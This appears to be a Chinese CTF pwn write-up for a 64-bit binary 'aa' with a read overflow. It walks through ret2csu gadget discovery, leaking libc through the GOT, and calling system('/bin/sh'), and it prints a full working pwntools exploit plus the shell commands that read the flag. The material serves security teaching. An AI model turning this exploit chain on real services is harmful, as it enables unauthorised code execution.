# `aa`（ret2csu + ret2libc）WriteUp

> 题目：星环杯/DASCTF 方向 pwn —— 一个 `read` 溢出、只有 write/read 两个导入函数的 64 位 ELF。
> 目标 flag：`CTF2{***}`
> 环境：Kali / pwntools / IDA；远程 `HOST`（TLS，SNI 要用该域名）。

---

## 1. 题目信息与保护

```
file aa: ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped
checksec: PIE 关闭 / NX 开启 / Canary 关闭 / RELRO partial
导入函数：write、read、__libc_start_main（没有 system，没有 execve）
```

保护一摆出来基本就定路线了：

| 保护 | 含义 |
|---|---|
| 无 PIE | 代码/数据地址固定（0x400000 起、0x600000 起），可以直接写死 |
| NX | 栈不可执行 → 不能塞 shellcode，只能 ROP |
| 无 Canary | 栈溢出不会被检测，直接覆盖返回地址 |
| 无 system/execve 导入 | 不能直接 ret2plt 调 system，要泄 libc 后 ret2libc |
| partial RELRO | GOT 可写（本题没用上，但可配合其他手法） |

## 2. 静态分析：漏洞点

`vulnerable_function`（0x4005e6）：

```c
ssize_t vulnerable_function()
{
  _BYTE buf[128];          // [rbp-0x80]
  write(1, "Input:\n", 7);
  return read(0, buf, 0x200);   // 读 0x200 字节进 128 字节的 buf -> 溢出
}
int main() { vulnerable_function(); write(1, "Hello, World!\n", 0xE); }
```

- 溢出长度：`0x80 + 8 = 0x88` 到 saved RIP。
- 程序没有循环，`main` 执行完直接退出，所以第一段利用后要 **ret 回 main（0x40061a）** 才能打第二段。

## 3. 为什么是 ret2csu

ROP 链需要把 `write` 的三个参数放进 `rdi/rsi/rdx`，但这个二进制里：

- 没有 `pop rdi; ret`；
- 没有 `pop rsi; ret`；
- 只有 `__libc_csu_init` 自带的一套万能 gadget。

所以要走 **ret2csu**：先泄露 GOT 里的 libc 地址，再回到 `main` 重新利用一次，第二次用 `read` 把 `"/bin/sh"` 和 `system` 地址写进 BSS，最后用 csu 的间接 call 触发 `system("/bin/sh")`。

## 4. 离线工具（本章为独立章节）

### 4.1 找 csu 两条 gadget 的五种方法

（详细说明也追加在 `exp_aa_final.py` 文件最下方，exp 正文未改动）

**方法 1：nm + objdump（未 strip 最省事）**

```bash
nm ./aa | grep -i csu              # __libc_csu_init
objdump -d ./aa | sed -n '/<__libc_csu_init>:/,/^$/p'
```

输出（本题实际值）：

```
400690: mov    rdx,r13
400693: mov    rsi,r14
400696: mov    edi,r15d
400699: call   QWORD PTR [r12+rbx*8]
...
4006a6: add    rsp,0x8
4006aa: pop    rbx
4006ab: pop    rbp
4006ac: pop    r12
4006ae: pop    r13
4006b0: pop    r14
4006b2: pop    r15
4006b4: ret
```

→ `pop_csu = 0x4006aa`（从 `add rsp,8` **之后**算）、`call_csu = 0x400690`。

**方法 2：ROPgadget**

```bash
ROPgadget --binary ./aa --depth 8 | grep -E "pop rbx ; pop rbp ; pop r12|mov rdx, r13"
```

```
0x00000000004006aa : pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x0000000000400690 : mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ; call qword ptr [r12 + rbx*8]
```

**方法 3：ropper**

```bash
ropper --file ./aa --search "pop rbx"
ropper --file ./aa --search "mov rdx, r13"
```

**方法 4：按机器码 direct 搜（strip 过也能用；IDA / xxd / python bytes.find）**

```
pop 链：  5B 5D 41 5C 41 5D 41 5E 41 5F C3
call 链： 4C 89 EA 4C 89 F6 44 89 FF 41 FF 14 DC
```

```python
data = open('./aa', 'rb').read()
print(hex(data.find(bytes.fromhex('5B5D415C415D415E415FC3'))))   # 0x6aa
```

IDA：Search → Sequence of bytes（或 `alt+b`）。

**方法 5：pwntools 程序化**

```python
from pwn import *
elf = ELF('./aa'); rop = ROP(elf)
pop_csu  = rop.find_gadget(['pop rbx','pop rbp','pop r12','pop r13',
                            'pop r14','pop r15','ret'])[0]
call_csu = rop.find_gadget(['mov rdx, r13','mov rsi, r14','mov edi, r15d',
                            'call qword ptr [r12 + rbx*8]'])[0]
```

**注意**：`find_gadget` 里的寄存器顺序必须照反汇编抄，写反就返回 `None`（本题很多教程版本写的是 `mov rdx, r15; mov edi, r13d`，那是另一份二进制）。

**找到之后要验证语义**（本地 gdb 或链里打一次 `write` 看参数）：

| 寄存器 | 作用 |
|---|---|
| r12 | 函数指针所在的**内存槽地址**（`call [r12+rbx*8]`） |
| r13 | → rdx（第三参数） |
| r14 | → rsi（第二参数） |
| r15d | → edi（第一参数，**只有 32 位，零扩展**） |
| rbx=0, rbp=1 | 让 `add rbx,1; cmp rbx,rbp` 相等，跳出循环 |

调用链后面的固定骨架（漏写就崩）：

```
[pop_csu] [rbx=0] [rbp=1] [r12] [r13] [r14] [r15] [call_csu]
[1 个 dummy，被 add rsp,8 吃掉] [6 个占位（pop rbx..r15）] [下一个目标地址]
```

### 4.2 单独一章：怎么找 `main` 的地址

**情况 A：二进制有符号（未 strip）——直接查**

```bash
nm ./aa | grep -w main            # 000000000040061a T main
readelf -s ./aa | grep ' main'    # 同样能从 .symtab 读到
```

工具里：
- IDA：函数列表 / 反编译里找 `main`；
- pwntools：`elf.symbols['main']`、`elf.functions['main'].address`；
- `objdump -d ./aa | grep '<main>:'`。

本题 `main = 0x40061a`。

**情况 B：二进制无符号（被 strip）——从 `_start` 反推（最通用）**

`_start` 是 ELF 入口（`readelf -h ./aa` 的 `Entry point`），它准备参数后调用 `__libc_start_main`，**第一个参数 rdi 就是 main**：

```
4004f0: xor    ebp,ebp
4004f2: mov    r9,rdx
4004f5: pop    rsi              ; argc
4004f6: mov    rdx,rsp          ; argv
4004f9: and    rsp,-16
...
40050d: mov    rdi,0x40061a     ; ← main 的地址在这里
400514: call   __libc_start_main
```

提取方法：

```bash
readelf -h ./aa | grep Entry      # 拿到 _start 地址
objdump -d ./aa | grep -A20 '<_start>:'     # 找 mov rdi, imm / lea rdi, [rip+x]
```

IDA 里看 `_start` 的 `mov rdi, offset main`，或 xref 到 `__libc_start_main` 的调用点，参数 1 就是 main。

**三个易错点**

1. **PIE 时拿到的是偏移**：`_start`/符号表里是相对基址的偏移，运行时还要 `+ base`；本题 non-PIE，直接就是绝对地址 `0x40061a`。
2. **别和 libc 里的 `__libc_start_main` 混淆**：那是 libc 的库函数（我们泄 GOT 的对象），不是程序的 `main`。
3. **有符号/无符号会影响可行性**：strip 只删 `.symtab`，不影响 GOT/PLT 和 `_start`，所以"无符号"照样能 ROP，只是找函数地址的路径换成从 `_start`/字符串 xref/特征码推。

## 5. 利用步骤

**Phase 1：泄 libc**

用 csu 调 `write(1, 0x600a58, 0x20)`，一次泄 4 个 GOT 项：

```
r12 = 0x600a58 (write GOT 槽)   r13 = 0x20 (rdx)   r14 = 0x600a58 (rsi)   r15d = 1 (rdi)
→ write(1, 0x600a58, 0x20) 泄出 write / read / __libc_start_main / __gmon_start__
→ ret 回 main(0x40061a)，程序会再打印一次 "Input:"
```

**识别 libc**：拿 leaked `write` 和 `__libc_start_main` 去 libc.rip 比对，精确匹配到 Ubuntu 16.04 的 glibc 2.23（`libc6_2.23-0ubuntu10/11_amd64`）：

```
write = 0xf72b0   read = 0xf7250   __libc_start_main = 0x20740   system = 0x45390
```

所以 `libc_base = leaked_write - 0xf72b0`，`system = libc_base + 0x45390`。

**Phase 2：第二次溢出 → system("/bin/sh")**

```
用 csu 调 read(0, 0x600b00, 0x100)，把 "/bin/sh\0" + p64(system) 写进 BSS
（0x600000 整页在运行时是 RW 的）
再用 csu：r12 = 0x600b08（槽里存着 system 地址）、r15d = 0x600b00（bss 地址低 32 位）
→ call [r12] = system("/bin/sh")
```

**为什么 `/bin/sh` 要放 BSS**：csu 只写 `edi`（32 位零扩展），`libc` 的地址是 `0x7f...`，32 位装不下；而 `0x600b00 < 4GB` 可以，所以先把字符串写进低地址的 BSS。

shell 里 `cat /flag` 得到：

```
CTF2{***}
uid=1000(ctf) gid=1000(ctf)
```

## 6. 完整 EXP（当时实际跑通、逐字节原样，未做任何精简）

> 说明：下面这份代码就是当时**真正运行并拿到 flag** 的脚本正文，逐字节照搬；唯一新增的是文件头一段「csu 调用链逐槽注释」（只加注释，不动任何代码行），正文每一行都与跑通时一致。可用 `sha256sum` 对照校验。
>
> - 文件：Kali 上跑的是 `exp_aa_final.py`；本目录 `exp_逐字节跑通版.py` 即其正文，离线可直接跑
> - 字节数：**5966**（含文件头逐槽注释）
> - SHA256：`b519588db90295e1f38d122c00c352efe991acd1a6bf603cbd3f3e275d9ab168`
> - 运行方式：`python3 exp_逐字节跑通版.py`（需 pwntools；Kali 上装好即可，注意 `ELF_PATH` 指到本地 `aa`）
> - 运行结果：`uid=1000(ctf)` + `CTF2{***}`
>
> 注：Kali 上 `exp_aa_final.py` 在**正文末尾**另外追加了一段注释形式的"找 csu gadget 的 5 种方法"附录（只影响阅读，不影响运行）；本目录的 `exp_带gadget附录.py` 就是那份带附录的完整版。```python
# -*- coding: utf-8 -*-
"""Full exploit for `aa` (ret2csu leak + ret2libc system('/bin/sh'))."""
# ============================================================================
# 【csu 调用链逐槽注释】——只加在文件头，正文代码逐字节未改
#
# 本题没有 pop rdi; ret，用 __libc_csu_init 里的一对 gadget 拼出任意函数调用：
#   pop_csu  = 0x4006aa : pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
#   call_csu = 0x400690 : mov rdx,r13; mov rsi,r14; mov edi,r15d;
#                         call qword ptr [r12+rbx*8];
#                         add rbx,1; cmp rbx,rbp; jne call_csu 附近;
#                         add rsp,8; pop rbx; pop rbp; pop r12; pop r13;
#                         pop r14; pop r15; ret
#
# 一次调用 = 8 个 qword（pop_csu + 6 个参数 + call_csu）+ 7 个占位 + 1 个返回目标：
#   [pop_csu][rbx][rbp][r12][r13][r14][r15][call_csu][0,0,0,0,0,0,0][ret_to]
#   （共 16 个 qword，就是 csu() 这一行 flat([...]) 的内容）
#     rbx=0 : call [r12+rbx*8] 的索引 -> 0 表示调 [r12] 里存的函数指针
#     rbp=1 : call 返回后 add rbx,1; cmp rbx,rbp 相等，恰好只循环一次（不写 1 会继续乱调）
#     r12   : 指向“函数指针槽”（GOT 项地址，或自己写进 BSS 的指针）
#     r13   : -> rdx（第三个参数）
#     r14   : -> rsi（第二个参数）
#     r15   : -> edi（第一个参数，mov edi,r15d 只写低 32 位，所以只能用 <4G 的地址）
#   7 个 0 : call_csu 调用完会 add rsp,8 再 pop 六个寄存器，共吃掉 7 个 qword，
#            第 8 个才是 ret 的目标（第一段链这里填 MAIN，第二段链这里填 pop_csu）
#
# 本 exp 的两段链：
#   stage1 = b'A'*0x88 + csu(0, 1, got_write, 0x20, got_write, 1, MAIN)
#       -> write(1, got_write, 0x20)，泄 write/read/__libc_start_main/_gmon_start__ 四个 GOT
#       -> 7 个 0 之后 ret 回 MAIN，程序会再打一次 "Input:"，方便接着发 stage2
#   stage2 = b'A'*0x88 + csu(0, 1, got_read, 0x100, BSS, 0, pop_csu)
#            + flat([0, 1, BSS_PTR, 0, 0, BSS, call_csu])
#       -> 第一段 csu：read(0, BSS=0x600b00, 0x100)，把 buf 读进 BSS；
#          7 个 0 之后 ret 到 pop_csu，开始第二段 csu：
#          rbx=0, rbp=1, r12=BSS_PTR(=BSS+8), r13=0, r14=0, r15=BSS
#          -> rdx=0, rsi=0, edi=0x600b00（零扩展后 rdi=0x600b00，正好等于 BSS）
#          -> call qword [BSS+8] = call system
#          -> 即 system(rdi=BSS)，而 BSS 里正是 "/bin/sh\0"（见下面的 buf）
#       buf = b'/bin/sh\0' + p64(system)，补 0x100：
#          BSS    : "/bin/sh\0"   <- 上面 r15=BSS 零扩展进 rdi 的参数
#          BSS+8  : p64(system)   <- 上面 r12=BSS_PTR 间接 call 的函数指针
#       第二段 call_csu 之后故意不再垫 7 个 0：system("/bin/sh") 会一直占着不放，
#       等 shell exit 才会继续弹栈，那时 flag 早拿到了，所以不需要后排返回地址。
#
# 一句话：POP+6 个参数+CALL 是一个“万能调用器”，rbx/rbp=0/1 保证只调一次；
#         第一次用它 read 把 "/bin/sh" 和 system 地址读进 BSS，
#         第二次把 [r12]=BSS+8 当函数指针、r15d=BSS 当 rdi，完成 system("/bin/sh")。
# ============================================================================
import sys
import time

from pwn import *

context.clear(arch='amd64', os='linux', log_level='info')

ELF_PATH = r'.tmp\kali\aa'
HOST = 'HOST'
PORT = 9999

elf = ELF(ELF_PATH, checksec=False)
pop_csu = 0x4006AA   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
call_csu = 0x400690  # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
MAIN = 0x40061A
ret_gadget = 0x4006B4
got_write = elf.got['write']
got_read = elf.got['read']

OFF_WRITE = 0xf72b0
OFF_READ = 0xf7250
OFF_LSM = 0x20740
OFF_SYSTEM = 0x45390
OFF_BINSH = 0x18cd57

BSS = 0x600b00          # whole 0x600000 page is mapped RW
BSS_PTR = BSS + 0x08    # holds system pointer


def csu(rbx, rbp, r12, r13, r14, r15, ret_to):
    return flat([pop_csu, rbx, rbp, r12, r13, r14, r15, call_csu,
                 0, 0, 0, 0, 0, 0, 0, ret_to])


def main():
    p = remote(HOST, PORT, ssl=True, sni=HOST)
    p.recvuntil(b'Input:\n', timeout=10)

    # ---- stage 1: leak write/read/__libc_start_main GOT ----
    stage1 = b'A' * 0x88 + csu(0, 1, got_write, 0x20, got_write, 1, MAIN)
    assert len(stage1) <= 0x200, len(stage1)
    p.send(stage1)
    data = p.recvn(0x20, timeout=10)
    w, r, lsm, gmon = [u64(data[i:i + 8]) for i in range(0, 0x20, 8)]
    log.info('leak write=%#x read=%#x lsm=%#x gmon=%#x', w, r, lsm, gmon)

    base_w = w - OFF_WRITE
    base_l = lsm - OFF_LSM
    if base_w != base_l:
        log.warning('libc base mismatch: %#x vs %#x (check libc offsets)', base_w, base_l)
    libc = base_w
    system = libc + OFF_SYSTEM
    log.success('libc base = %#x  system = %#x', libc, system)

    # main will loop -> prints Input: again, waits for our second payload
    p.recvuntil(b'Input:\n', timeout=10)

    # ---- stage 2: read /bin/sh + system ptr into BSS, then call system ----
    stage2 = b'A' * 0x88 + csu(0, 1, got_read, 0x100, BSS, 0, pop_csu)
    stage2 += flat([0, 1, BSS_PTR, 0, 0, BSS, call_csu])
    assert len(stage2) <= 0x200, len(stage2)
    p.send(stage2)
    time.sleep(0.2)
    buf = b'/bin/sh\x00' + p64(system)
    buf = buf.ljust(0x100, b'\x00')
    p.send(buf)
    time.sleep(0.4)

    p.sendline(b'echo PWNED; id; ls -la /; cat /flag* 2>/dev/null; cat /home/*/flag* 2>/dev/null')
    time.sleep(1.0)
    out = p.recvrepeat(3)
    print('=== shell output ===')
    try:
        print(out.decode('utf-8', 'replace'))
    except Exception:
        print(out)
    p.close()
    return out


if __name__ == '__main__':
    main()
```

## 7. 踩坑对照（原 exp.py 的三处错误）

| 项 | 原 exp 写法 | 正确写法 / 原因 |
|---|---|---|
| csu call gadget 签名 | `mov rdx, r15; mov rsi, r14; mov edi, r13d` | 实际是 `mov rdx, r13; mov rsi, r14; mov edi, r15d`（r13/r15 反了）→ `find_gadget` 返回 `None` |
| 调用链骨架 | `call_csu` 后只写了 1 dummy + RET + MAIN | 必须 1 dummy + **6 个占位** + 下一个目标（call 后的 `add rsp,8; pop×6; ret`） |
| main 地址 | `MAIN = 0x4003b4` | 0x4003b4 是 `.dynstr` 里字符串 `"__libc_start_main"` 的地址；真 main = **0x40061a** |
| 泄密设计 | `write(1, &gift2, 0)`（rdx=0） | 写 0 字节无意义；应 `write(1, GOT, 0x20)` 泄 4 个地址 |
| GOT 地址 | 注释里写 `0x601068` | 那是教程里另一份二进制的 GOT；本题 write=0x600a58 / read=0x600a60 / lsm=0x600a68 |
| 溢出偏移 | `0x88` | ✅ 正确（buf 0x80 + saved rbp 8） |
| 远程连接 | `remote(..., ssl=True, sni=...)` | ✅ 正确 |

## 8. 附录：什么是有符号 / 无符号

### 8.1 二进制语境：符号表（symbol table）

ELF 里有两个符号表，**"有符号/无符号"说的是这个**：

| | `.symtab`（静态符号表） | `.dynsym`（动态符号表） |
|---|---|---|
| 内容 | 编译/链接时产生的**所有**符号：函数名、全局变量名（`main`、`vulnerable_function`…） | 只含**动态链接必需**的导入/导出符号（`write`、`read`、`__libc_start_main`） |
| 会被 strip 删掉吗 | **会**（`strip ./aa` 主要就是删它） | 不会（删了程序就跑不起来） |

所以：

- **有符号（not stripped）**：`.symtab` 还在 → `nm`/`readelf -s`/IDA 直接看到 `main` 等函数名，定位最快；
- **无符号（stripped）**：`.symtab` 被删 → `nm` 只显示 `no symbols`（或只剩 `.dynsym` 的动态符号），函数名丢失，但**代码地址、GOT/PLT、`_start` 都还在**，ROP 照样能打，只是"找函数"要换成：
  1. 从入口 `_start` 推（`mov rdi, main`）——本题方法；
  2. 字符串 xref（`"Input:\n"` → 引用它的函数就是目标函数）；
  3. GOT/PLT 反查（`call [got]` 的调用点）；
  4. 特征码 / 编译器特征（FLIRT 签名、函数序言模式）。

判断命令：

```bash
file ./aa                       # ... not stripped / stripped
readelf -S ./aa | grep symtab   # 有没有 .symtab
nm ./aa                         # no symbols -> 无符号
```

> 本题 `file` 显示 **not stripped**，所以 `nm ./aa | grep main` 直接拿到 0x40061a；如果被 strip，就按 4.2 的"情况 B"从 `_start` 的 `mov rdi, 0x40061a` 反推。

### 8.2 顺带：整数有符号 / 无符号（和本题也相关）

C 语言里 `signed int` 和 `unsigned int` 是同一个 32 位存储、解释方式不同：

- `signed`：最高位当符号位（`-1` = `0xFFFFFFFF`）；
- `unsigned`：全是数值（`0xFFFFFFFF` = 4294967295）。

本题里的关联点：csu 用的是 **`mov edi, r15d`** —— 写 `edi` 会把高 32 位**清零（零扩展）**，所以 `rdi` 只能表示 `0 ~ 0xFFFFFFFF` 的地址。而 `libc` 地址是 `0x7f...`（64 位），`edi` 装不下——这就是为什么 `"/bin/sh"` 不能直接指向 libc 里的字符串，必须先写进 BSS（`0x600b00 < 4GB`）再让 csu 用 `edi` 指过去。

（同理，pwntools 里 `p32`/`p64`、`struct.pack('<I')` 和 `<i` 的区别也是"signed/unsigned 解释"问题。）

---

## 9. 时间线 / 附件

- `aa`：题目二进制（5361 字节 ELF，not stripped）
- `exp.py`：原始尝试（未改）
- `exp_aa_final.py`：可用 EXP（正文未改，末尾追加"找 gadget 五种方法"附录）
- 本题 flag：`CTF2{***}`
